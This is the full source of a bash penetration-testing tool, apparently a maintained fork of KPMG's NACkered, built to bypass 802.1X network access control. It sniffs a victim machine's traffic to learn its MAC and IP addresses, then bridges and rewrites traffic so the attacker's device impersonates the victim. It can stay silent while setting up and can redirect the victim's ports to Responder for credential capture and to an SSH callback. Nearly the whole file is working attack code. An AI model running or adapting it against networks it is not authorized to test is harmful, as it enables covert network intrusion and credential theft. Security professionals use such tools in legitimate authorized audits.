#!/bin/bash
set -e

# -----
# Name: nac_audit_setup.sh
# scip AG - Michael Schneider
# -----
# Original Script:
# Matt E - NACkered v2.92.2 - KPMG LLP 2014
# KPMG UK Cyber Defence Services
# -----

## Variables
VERSION="0.6.6-1795996800"
RANDOMIZE=0

CMD_ARPTABLES=/usr/sbin/arptables
CMD_EBTABLES=/usr/sbin/ebtables
CMD_IPTABLES=/usr/sbin/iptables

## Optional shell configuration file (see nac-audit.conf.example), loaded
## before the options are parsed; options given on the command line win.
CONFIG_FILE=/etc/nac-audit/nac-audit.conf
CONFIG_FILE_EXPLICIT=0

## Shell-sourceable state file with the learned network configuration,
## written after a successful connection setup for other tools to consume.
STATE_FILE=/run/nac-audit/state

## Text color variables - saves retyping these awful ANSI codes
TXTRST="\e[0m" # Text reset
SUCC="\e[1;32m" # green
INFO="\e[1;34m" # blue
WARN="\e[1;31m" # red
INP="\e[1;36m" # cyan

BRINT=br0 # bridge interface
SWINT=eth0 # network interface plugged into switch
COMPINT=eth1 # network interface plugged into victim machine

## Set derived defaults (SWMAC, BRIP, BRGW). Applied after the configuration
## file is loaded, so the file (or RANDOMIZE=1) can provide its own values.
InitDerivedValues() {
    if [ "$RANDOMIZE" -ne 0 ]; then
        THIRD_OCTET=$(( (RANDOM % 254) + 1 ))
    fi

    if [ -z "${SWMAC:-}" ]; then
        if [ "$RANDOMIZE" -eq 0 ]; then
            SWMAC=00:11:22:33:44:55
        else
            SWMAC=$(printf '02:%02x:%02x:%02x:%02x:%02x\n' $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)) $((RANDOM % 256)))
        fi
    fi

    if [ -z "${BRIP:-}" ]; then
        if [ "$RANDOMIZE" -eq 0 ]; then
            BRIP=169.254.66.66 # IP address for the bridge
        else
            while :; do
                LAST_OCTET=$(( RANDOM % 256 ))
                # avoid .0, .1, .255 for the "random" one so it doesn't collide with the first IP or be a broadcast/network addr
                if [[ $LAST_OCTET -ne 0 && $LAST_OCTET -ne 1 && $LAST_OCTET -ne 255 ]]; then
                    break
                fi
            done
            BRIP="169.254.${THIRD_OCTET}.${LAST_OCTET}" # IP address for the bridge
        fi
    fi

    if [ -z "${BRGW:-}" ]; then
        if [ "$RANDOMIZE" -eq 0 ]; then
            BRGW=169.254.66.1 # Gateway IP address for the bridge
        else
            BRGW="169.254.${THIRD_OCTET}.1" # Gateway IP address for the bridge
        fi
    fi
}

MAX_AUTONOMOUS_RETRIES=5
CAPTURE_COUNT=32
TEMP_FILE=/tmp/tcpdump.pcap
OPTION_RESPONDER=0
OPTION_SSH=0
OPTION_AUTONOMOUS=0
OPTION_CONNECTION_SETUP_ONLY=0
OPTION_INITIAL_SETUP_ONLY=0
OPTION_RESET=0

## Ports for tcpdump
TCPDUMP_PORT_1=88
TCPDUMP_PORT_2=445

## Ports to redirect for Responder (-R); traffic to the victim IP on these
## ports is DNAT'd to the bridge IP, on the same port.
RESPONDER_TCP_PORTS="21 25 80 110 143 443 445 587 139 389 1433 3128"
RESPONDER_UDP_PORTS="53 137 138 389 1434 5553"

DPORT_SSH=50222 #SSH call back port use victimip:50022 to connect to attackerbox:sshport
PORT_SSH=50022
SSH_SERVICE=ssh #systemd unit that provides the SSH daemon (Debian: ssh, NixOS: sshd)
RANGE=61000-62000 #Ports for my traffic on NAT

## Custom service callbacks: redirect traffic to the victim IP on a port to
## the bridge IP on another port, for services other than Responder/SSH.
## Space separated list of <tcp|udp>:<victim port>:<bridge port> specs.
CALLBACKS=""
## systemd units started (best-effort) once the redirections are in place.
CALLBACK_SERVICES=""

## display usage hints
Usage() {
    echo -e "$0 v$VERSION usage:"
    echo "    -1 <eth>    network interface plugged into switch"
    echo "    -2 <eth>    network interface plugged into victim machine"
    echo "    -a          autonomous mode"
    echo "    -c          start connection setup only"
    echo "    -C <file>   load this configuration file (default: /etc/nac-audit/nac-audit.conf)"
    echo "    -g <MAC>    set gateway MAC address (GWMAC) manually"
    echo "    -t <MAC>    set target (printer or computer) MAC address (COMMAC) manually"
    echo "    -T <IP>     set target (printer or computer) IP address (COMIP) manually"
    echo "    -f <RANGE>  filter out all outbound connection except on this range (cautious mode, for Red Team)"
    echo "    -s <IP>     set source IP address for communication with COMP. WARNING: IP address must exist, for supplicant ARP request to succeed"
    echo "    -h          display this help"
    echo "    -i          start initial setup only"
    echo "    -r          reset all settings"
    echo "    -R          enable port redirection for Responder"
    echo "    -S          enable port redirection for OpenSSH and start the service"
    echo "    -X <SPEC>   redirect a custom service, SPEC is <tcp|udp>:<victim port>:<bridge port> (repeatable)"
    exit 0
}

## display version info
Version() {
    echo -e "$0 v$VERSION"
    exit 0
}

## Make sure we're running as root, everything below relies on it
CheckRoot() {
    if [ "$EUID" -ne 0 ]; then
        echo -e "$WARN [ ! ] This script must be run as root.$TXTRST"
        exit 1
    fi
}

## Validate a MAC address in xx:xx:xx:xx:xx:xx form
IsValidMac() {
    [[ $1 =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]
}

## Validate an IPv4 address, rejecting octets above 255
IsValidIp() {
    local ip=$1
    local octet
    [[ $ip =~ ^[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}$ ]] || return 1
    for octet in ${ip//./ }; do
        (( 10#$octet <= 255 )) || return 1
    done
}

## Validate a TCP/UDP port number
IsValidPort() {
    [[ $1 =~ ^[0-9]+$ ]] && [ "$1" -ge 1 ] && [ "$1" -le 65535 ]
}

## Validate custom callback specs before anything is reconfigured, so a
## typo cannot abort the script half-way through with the OUTPUT DROP
## rules still in place.
ValidateCallbacks() {
    local spec ext int
    for spec in $CALLBACKS; do
        if ! [[ $spec =~ ^(tcp|udp):([0-9]+):([0-9]+)$ ]]; then
            echo -e "$WARN [ ! ] Invalid callback '$spec'; expected <tcp|udp>:<port>:<port>.$TXTRST"
            exit 1
        fi
        # BASH_REMATCH is global (and reset by IsValidPort's =~), so
        # capture the groups before validating them.
        ext="${BASH_REMATCH[2]}"
        int="${BASH_REMATCH[3]}"
        if ! IsValidPort "$ext" || ! IsValidPort "$int"; then
            echo -e "$WARN [ ! ] Invalid callback '$spec'; ports must be 1-65535.$TXTRST"
            exit 1
        fi
    done
}

## Load the optional configuration file. Shell-sourceable, so it must only
## contain variable assignments (it is read as root). Values it sets are
## overridden by the options on the command line.
LoadConfig() {
    if [ -r "$CONFIG_FILE" ]; then
        # shellcheck source=/dev/null
        . "$CONFIG_FILE"
    elif [ "$CONFIG_FILE_EXPLICIT" -eq 1 ]; then
        echo -e "$WARN [ ! ] Configuration file $CONFIG_FILE not found or not readable, using built-in defaults.$TXTRST"
    fi
}

## Check if we got all needed parameters
CheckParams() {
    while getopts ":1:2:acg:f:s:t:T:C:X:hirRS" opts
    do
        case "$opts" in
            "1")
                SWINT=$OPTARG
                ;;
            "2")
                COMPINT=$OPTARG
                ;;
            "a")
                OPTION_AUTONOMOUS=1
                ;;
            "c")
                OPTION_CONNECTION_SETUP_ONLY=1
                ;;
            "g")
                GWMAC=$OPTARG
                ;;
            "t")
                COMPMAC=$OPTARG
                ;;
            "T")
                COMIP=$OPTARG
                ;;
            "C")
                CONFIG_FILE=$OPTARG
                CONFIG_FILE_EXPLICIT=1
                ;;
            "X")
                CALLBACKS="${CALLBACKS:+$CALLBACKS }$OPTARG"
                ;;
            "f")
                RESTRICT_TO_DEST_RANGE=$OPTARG
                ;;
            "s")
                TO_COMP_SOURCE_IP=$OPTARG
                ;;
            "h")
                Usage
                ;;
            "i")
                OPTION_INITIAL_SETUP_ONLY=1
                ;;
            "r")
                OPTION_RESET=1
                ;;
            "R")
                OPTION_RESPONDER=1
                ;;
            "S")
                OPTION_SSH=1
                ;;
            *)
                OPTION_RESPONDER=0
                OPTION_SSH=0
                OPTION_AUTONOMOUS=0
                ;;
        esac
    done
}

InitialSetup() {

    # Drop any state left over from a previous run
    rm -f "$STATE_FILE" 2>/dev/null || true

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Starting NAC audit! Stay tuned...$TXTRST"
        echo
    fi

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Doing some ground work$TXTRST"
        echo
    fi

    # Stop NetworkManager (best-effort: may already be stopped or not installed)
    systemctl stop NetworkManager.service 2>/dev/null || true
    # Disable IPv6 temporarly
    SYSCTL_SETTING_IPv6=$(sysctl -n net.ipv6.conf.all.disable_ipv6)
    if [ "$SYSCTL_SETTING_IPv6" -eq 0 ]; then
        sysctl -w net.ipv6.conf.all.disable_ipv6=1
    fi
    # Reset DNS resolver
    echo "" > /etc/resolv.conf

    # Turn off multicast to prevent initial IGMP messages
    ip link set $SWINT multicast off
    ip link set $COMPINT multicast off

    # Stop NTP services
    declare -a NTP_SERVICES=("ntp.service" "ntpsec.service" "chronyd.service" "systemd-timesyncd.service")
    for NTP_SERVICE in "${NTP_SERVICES[@]}"
    do
        if systemctl is-active --quiet "$NTP_SERVICE"; then
            systemctl stop "$NTP_SERVICE"
        fi
    done
    timedatectl set-ntp false || true

    # get SWINT MAC address automatically
    SWMAC=`ifconfig $SWINT | grep -i ether | awk '{ print $2 }'`

    if ! IsValidMac "$SWMAC"; then
        echo -e "$WARN [ ! ] Could not determine a valid switch-side MAC address (SWMAC='$SWMAC') from $SWINT.$TXTRST"
        exit 1
    fi

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$SUCC [ + ] Ground work done.$TXTRST"
        echo
    fi

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Starting bridge configuration$TXTRST"
        echo
    fi

    brctl addbr $BRINT # create bridge
    brctl addif $BRINT $COMPINT # add computer side to bridge
    brctl addif $BRINT $SWINT # add switch side to bridge

    # Disable STP for the bridge in order to avoid leaking the bridge's MAC
    ip link set dev $BRINT type bridge stp_state 0
    ip link set dev $BRINT type bridge forward_delay 0

    # Forward EAP packets (bit 3 = 8) & LLDP packets (bit 14 = 16384)
    echo 16392 > /sys/class/net/$BRINT/bridge/group_fwd_mask # forward EAP packets

    # Ensuring br_netfilter is available for bridge iptables support
    if [ ! -d /proc/sys/net/bridge ]; then
        echo -e "$INFO [ * ] br_netfilter not loaded, attempting to load module$TXTRST"
        modprobe br_netfilter 2>/dev/null || true
        sleep 1
    fi

    if [ -d /proc/sys/net/bridge ]; then
        echo 1 > /proc/sys/net/bridge/bridge-nf-call-iptables
    else
        echo -e "$WARN [ ! ] br_netfilter not available, continuing without bridge iptables support$TXTRST"
    fi

    ifconfig $COMPINT 0.0.0.0 up promisc # bring up comp interface
    ifconfig $SWINT 0.0.0.0 up promisc # bring up switch interface

    if [ "$RANDOMIZE" -eq 0 ]; then
        macchanger -m 00:12:34:56:78:90 $BRINT # Swap MAC of bridge to an initialisation value
    else
        macchanger -A $BRINT # Swap MAC of bridge to an initialisation value
    fi
    macchanger -m $SWMAC $BRINT # Swap MAC of bridge to the switch side MAC

    ## Bringing up the Bridge
    ifconfig $BRINT 0.0.0.0 up promisc

    ## Set default iptables forward policy to ACCEPT to avoid bridge from being non functional
    $CMD_IPTABLES -P FORWARD ACCEPT

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$SUCC [ + ] Bridge up, should be dark.$TXTRST"
        echo
        echo -e "$INP [ # ] Connect Ethernet cables to adapters...$TXTRST"
        echo -e "$INP [ # ] Wait for 30 seconds then press any key...$TXTRST"
        echo -e "$WARN [ ! ] Victim machine should work at this point - if not, bad times are coming - run!!$TXTRST"
        read -p " " -n1 -s
        echo
    else
        sleep 25s
    fi
}

ConnectionSetup() {

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Resetting connection$TXTRST"
        echo
    fi

    ## Best-effort: not every driver supports forcing a renegotiation
    ethtool -r $COMPINT 2>/dev/null || true
    ethtool -r $SWINT 2>/dev/null || true

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Listening for TCP traffic...$TXTRST"
        echo
    fi

    ## PCAP and look for SYN packets coming from the victim PC to get the source IP address, source mac, and gateway MAC
    ## We capture 32 packets by default and run a vote to identify the most likely network configuration
    ATTEMPT=1
    while :; do

        if [[ -n "$COMPMAC" && -n "$COMIP" && -n "$GWMAC" ]]; then
            echo -e "$INFO [ * ] Info: COMPMAC: $COMPMAC, GWMAC: $GWMAC, COMIP: $COMIP $TXTRST"
            echo -e "$INFO [ * ] Skip packet capture as values are manually provided $TXTRST"
        else
            echo -e "$INFO [ * ] Listening for TCP traffic ($CAPTURE_COUNT packets)...$TXTRST"
            tcpdump -i $COMPINT -s0 -w $TEMP_FILE -c $CAPTURE_COUNT 'tcp[13] & 18 == 2'
        fi

        CAPTURE_OK=1
        if [[ -z "$COMPMAC" || -z "$GWMAC" || -z "$COMIP" ]]; then

            SAMPLES=`tcpdump -r $TEMP_FILE -nne tcp 2>/dev/null | awk '{print $2","$4$10}' | cut -f 1-4 -d.`

            ## Tally identical triples; the most frequent one sorts to the top
            VOTE=`echo "$SAMPLES" | sort | uniq -c | sort -rn -k1,1`
            TOTAL=`echo "$SAMPLES" | grep -c .`
            TOP_COUNT=`echo "$VOTE" | head -n 1 | awk '{print $1}'`
            TOP_TRIPLE=`echo "$VOTE" | head -n 1 | awk '{print $2}'`

            if [ "$TOTAL" -eq 0 ]; then
                echo -e "$WARN [ ! ] No TCP SYN packets were captured. Re-run, check the interface, or supply -t/-g/-T manually.$TXTRST"
                CAPTURE_OK=0
            elif [ "$TOTAL" -lt "$CAPTURE_COUNT" ]; then
                echo -e "$WARN [ ! ] Only captured $TOTAL of the requested $CAPTURE_COUNT packet(s) - capture was cut short, refusing to vote on an incomplete sample. Re-run, check the interface, or supply -t/-g/-T manually.$TXTRST"
                CAPTURE_OK=0
            elif [ -z "$TOP_COUNT" ] || [ $(( TOP_COUNT * 2 )) -le "$TOTAL" ]; then
                echo -e "$WARN [ ! ] Captured $TOTAL packet(s) but found no clear majority for a single MAC/IP address pairing (best guess seen in only $TOP_COUNT of $TOTAL). Re-run to sample again, or supply -t/-g/-T manually.$TXTRST"
                CAPTURE_OK=0
            else
                [ -z "$COMPMAC" ] && COMPMAC=`echo "$TOP_TRIPLE" | awk -F ',' '{print $1}'`
                [ -z "$GWMAC" ] && GWMAC=`echo "$TOP_TRIPLE" | awk -F ',' '{print $2}'`
                [ -z "$COMIP" ] && COMIP=`echo "$TOP_TRIPLE" | awk -F ',' '{print $3}'`
            fi
        fi

        if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
            echo
            echo -e "$INFO [ * ] Processing packet and setting variables $TXTRST"
            echo -e "$INFO [ * ] Info: COMPMAC: $COMPMAC, GWMAC: $GWMAC, COMIP: $COMIP $TXTRST"
            echo
        fi

        ## Validate what we captured (or were given) before we act on it
        if [ "$CAPTURE_OK" -eq 1 ]; then
            if ! IsValidMac "$COMPMAC"; then
                echo -e "$WARN [ ! ] Could not determine a valid victim MAC address (COMPMAC='$COMPMAC'). Re-run with -t <MAC> to set it manually.$TXTRST"
                CAPTURE_OK=0
            elif ! IsValidMac "$GWMAC"; then
                echo -e "$WARN [ ! ] Could not determine a valid gateway MAC address (GWMAC='$GWMAC'). Re-run with -g <MAC> to set it manually.$TXTRST"
                CAPTURE_OK=0
            elif ! IsValidIp "$COMIP"; then
                echo -e "$WARN [ ! ] Could not determine a valid victim IP address (COMIP='$COMIP'). Re-run with -T <IP> to set it manually.$TXTRST"
                CAPTURE_OK=0
            fi
        fi

        [ "$CAPTURE_OK" -eq 1 ] && break

        ## Decide whether to retry. Only autonomous mode retries at all
        if [ "$OPTION_AUTONOMOUS" -ne 0 ] && [ "$ATTEMPT" -lt "$MAX_AUTONOMOUS_RETRIES" ]; then
            ATTEMPT=$((ATTEMPT + 1))
            echo -e "$WARN [ ! ] Autonomous mode: retrying capture automatically (attempt $ATTEMPT/$MAX_AUTONOMOUS_RETRIES)...$TXTRST"
            ## Clear only the values that came from capture, so this attempt
            ## listens fresh instead of re-using last attempt's (bad) answer
            COMPMAC=""
            GWMAC=""
            COMIP=""
            continue
        fi

        exit 1
    done

    ## Going Silent
    $CMD_ARPTABLES -A OUTPUT -o $SWINT -j DROP
    $CMD_ARPTABLES -A OUTPUT -o $COMPINT -j DROP
    $CMD_IPTABLES -A OUTPUT -o $COMPINT -j DROP
    $CMD_IPTABLES -A OUTPUT -o $SWINT -j DROP

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Bringing up interface with bridge side IP address, setting up Layer 2 rewrite and default route. $TXTRST"
        echo
    fi
    ifconfig $BRINT $BRIP up promisc

    ## Setting up Layer 2 rewrite
    ## If script was called with -c, we need to find the MAC of the interface towards the switch.
    if [ "$OPTION_CONNECTION_SETUP_ONLY" -eq 1 ]; then
        SWMAC=`ifconfig $SWINT | grep -i ether | awk '{ print $2 }'`
    fi

    if ! IsValidMac "$SWMAC"; then
        echo -e "$WARN [ ! ] Could not determine a valid switch-side MAC address (SWMAC='$SWMAC') from $SWINT.$TXTRST"
        exit 1
    fi

    $CMD_EBTABLES -t nat -A POSTROUTING -s $SWMAC -o $SWINT -j snat --to-src $COMPMAC
    $CMD_EBTABLES -t nat -A POSTROUTING -s $SWMAC -o $BRINT -j snat --to-src $COMPMAC
    $CMD_EBTABLES -t nat -A POSTROUTING -s $SWMAC -o $COMPINT -j snat --to-src $GWMAC

    ## Manually set MAC resolution & routing for legitimate supplicant COMP
    if [ ! -z "$TO_COMP_SOURCE_IP" ]; then ## Only if parameter -s is used
        arp -s -i $BRINT $COMIP $COMPMAC
        route add -host $COMIP dev $BRINT
    fi

    ## Create default routes so we can route traffic - all traffic goes to the bridge gateway and this traffic gets Layer 2 sent to GWMAC
    arp -s -i $BRINT $BRGW $GWMAC
    # In case filter-out mode is specified, we only route traffic in the defined range
    if [ -n "$RESTRICT_TO_DEST_RANGE" ]; then
        ip route add $RESTRICT_TO_DEST_RANGE via $BRGW dev $BRINT metric 10
    else
        ip route add default via $BRGW dev $BRINT metric 10
    fi

    ## SSH CALLBACK if we receive inbound on br0 for VICTIMIP:DPORT forward to BRIP on SSH
    if [ "$OPTION_SSH" -eq 1 ]; then

        if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
            echo
            echo -e "$INFO [ * ] Setting up SSH reverse shell inbound on $COMIP:$DPORT_SSH and start OpenSSH daemon $TXTRST"
            echo
        fi
        $CMD_IPTABLES -t nat -A PREROUTING -i $BRINT -d $COMIP -p tcp --dport $DPORT_SSH -j DNAT --to $BRIP:$PORT_SSH
    fi

    if [ "$OPTION_RESPONDER" -eq 1 ]; then

        if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
            echo
            echo -e "$INFO [ * ] Setting up all inbound ports for Responder $TXTRST"
            echo
        fi

        for PORT in $RESPONDER_TCP_PORTS; do
            $CMD_IPTABLES -t nat -A PREROUTING -i $BRINT -d $COMIP -p tcp --dport $PORT -j DNAT --to $BRIP:$PORT
        done
        for PORT in $RESPONDER_UDP_PORTS; do
            $CMD_IPTABLES -t nat -A PREROUTING -i $BRINT -d $COMIP -p udp --dport $PORT -j DNAT --to $BRIP:$PORT
        done
    fi

    ## Custom service callbacks
    if [ -n "$CALLBACKS" ]; then

        if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
            echo
            echo -e "$INFO [ * ] Setting up custom callbacks ($CALLBACKS) $TXTRST"
            echo
        fi

        for SPEC in $CALLBACKS; do
            PROTO="${SPEC%%:*}"
            REST="${SPEC#*:}"
            EXT="${REST%%:*}"
            INT="${REST#*:}"
            $CMD_IPTABLES -t nat -A PREROUTING -i $BRINT -d $COMIP -p $PROTO --dport $EXT -j DNAT --to $BRIP:$INT
        done
    fi

    ## Setting up Layer 3 rewrite rules to allow to communicate with COMP (legitimate supplicant)
    if [ ! -z "$TO_COMP_SOURCE_IP" ]; then ## Only if parameter -s is used
        $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -d $COMIP -j SNAT -p tcp --to $TO_COMP_SOURCE_IP:$RANGE
        $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -d $COMIP -j SNAT -p udp --to $TO_COMP_SOURCE_IP:$RANGE
        $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -d $COMIP -j SNAT -p icmp --to $TO_COMP_SOURCE_IP
    fi

    # Setting up Layer 3 rewrite rules
    # Anything on any protocol leaving OS on BRINT with BRIP rewrite it to COMIP and give it a port in the range for NAT
    $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -p tcp -j SNAT --to $COMIP:$RANGE
    $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -p udp -j SNAT --to $COMIP:$RANGE
    $CMD_IPTABLES -t nat -A POSTROUTING -o $BRINT -s $BRIP -p icmp -j SNAT --to $COMIP

    ## START SSH
    if [ "$OPTION_SSH" -eq 1 ]; then
        # Best-effort and non-fatal: distros name the unit differently
        # (Debian: ssh.service, NixOS: sshd.service). Failing to start the
        # daemon must not abort the script, it would otherwise leave the
        # OUTPUT DROP rules in place and the device dark.
        if ! systemctl start "$SSH_SERVICE.service" 2>/dev/null; then
            if ! systemctl start sshd.service 2>/dev/null; then
                echo -e "$WARN [ ! ] Could not start the SSH daemon ($SSH_SERVICE.service or sshd.service); start it manually.$TXTRST"
            fi
        fi
    fi

    ## START CUSTOM CALLBACK SERVICES
    if [ -n "$CALLBACK_SERVICES" ]; then
        for SVC in $CALLBACK_SERVICES; do
            if ! systemctl start "$SVC" 2>/dev/null; then
                echo -e "$WARN [ ! ] Could not start $SVC; start it manually.$TXTRST"
            fi
        done
    fi

    ## Finish
    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$SUCC [ + ] All setup steps complete; check ports are still lit and operational $TXTRST"
        echo
    fi

    ## Cautious-mode filtering rules
    if [ -n "$RESTRICT_TO_DEST_RANGE" ]; then
        # Allow only selected outbound traffic from your machine
        $CMD_IPTABLES -A OUTPUT -o $BRINT -s $BRIP -d $RESTRICT_TO_DEST_RANGE -j ACCEPT
        # Drop all the rest
        $CMD_IPTABLES -A OUTPUT -o $BRINT -s $BRIP -j DROP
    fi

    ## Re-enabling traffic flow; monitor ports for lockout
    $CMD_ARPTABLES -D OUTPUT -o $SWINT -j DROP
    $CMD_ARPTABLES -D OUTPUT -o $COMPINT -j DROP
    $CMD_IPTABLES -D OUTPUT -o $COMPINT -j DROP
    $CMD_IPTABLES -D OUTPUT -o $SWINT -j DROP

    ## Housecleaning
    rm -f "$TEMP_FILE"

    ## Persist the learned/applied configuration so follow-up tools (Responder,
    ## SSH callbacks, C2, ...) do not have to scrape the log.
    if [ -n "$STATE_FILE" ]; then
        mkdir -p "$(dirname "$STATE_FILE")" 2>/dev/null || true
        if ! ( umask 077; cat > "$STATE_FILE" <<EOF
# Written by nac_audit_setup.sh on $(date -Is); sourceable or greppable
BRINT=$BRINT
SWINT=$SWINT
COMPINT=$COMPINT
BRIP=$BRIP
BRGW=$BRGW
SWMAC=$SWMAC
COMPMAC=$COMPMAC
GWMAC=$GWMAC
COMIP=$COMIP
DPORT_SSH=$DPORT_SSH
PORT_SSH=$PORT_SSH
RANGE=$RANGE
CALLBACKS="$CALLBACKS"
CALLBACK_SERVICES="$CALLBACK_SERVICES"
RESPONDER=$OPTION_RESPONDER
SSH=$OPTION_SSH
EOF
        ) 2>/dev/null; then
            echo -e "$WARN [ ! ] Could not write state file $STATE_FILE$TXTRST"
        fi
    fi

    ## All done!
    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INP [ * ] Time for fun & profit $TXTRST"
        echo
    fi
}

Reset() {

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$INFO [ * ] Resetting all settings $TXTRST"
        echo
    fi

    ## Bringing bridge down
    ifconfig $BRINT down 2>/dev/null || true
    brctl delbr $BRINT 2>/dev/null || true

    ## Delete default route
    arp -d -i $BRINT $BRGW $GWMAC 2>/dev/null || true
    route del default dev $BRINT 2>/dev/null || true

    # Remove the learned state along with the configuration
    rm -f "$STATE_FILE" 2>/dev/null || true

    # Flush EB, ARP- and IPTABLES
    $CMD_EBTABLES -F
    $CMD_EBTABLES -F -t nat
    $CMD_ARPTABLES -F
    $CMD_IPTABLES -F
    $CMD_IPTABLES -F -t nat

    if [ "$OPTION_AUTONOMOUS" -eq 0 ]; then
        echo
        echo -e "$SUCC [ + ] All reset steps are completed. $TXTRST"
        echo
    fi
}

## Main
# First pass over the options: pick up -C so the configuration file is
# loaded before the regular parsing; that way every option given on the
# command line overrides the value it may have set.
while getopts ":C:" PREOPTS; do
    case "$PREOPTS" in
        C)
            CONFIG_FILE=$OPTARG
            CONFIG_FILE_EXPLICIT=1
            ;;
        *) ;;
    esac
done
OPTIND=1
LoadConfig
InitDerivedValues
CheckParams $@
ValidateCallbacks
CheckRoot

if [ "$OPTION_RESET" -eq 1 ]; then
    Reset
    exit 0
fi

if [ "$OPTION_INITIAL_SETUP_ONLY" -eq 1 ]; then
    InitialSetup
    exit 0
fi

if [ "$OPTION_CONNECTION_SETUP_ONLY" -eq 1 ]; then
    ConnectionSetup
    exit 0
fi

InitialSetup
ConnectionSetup
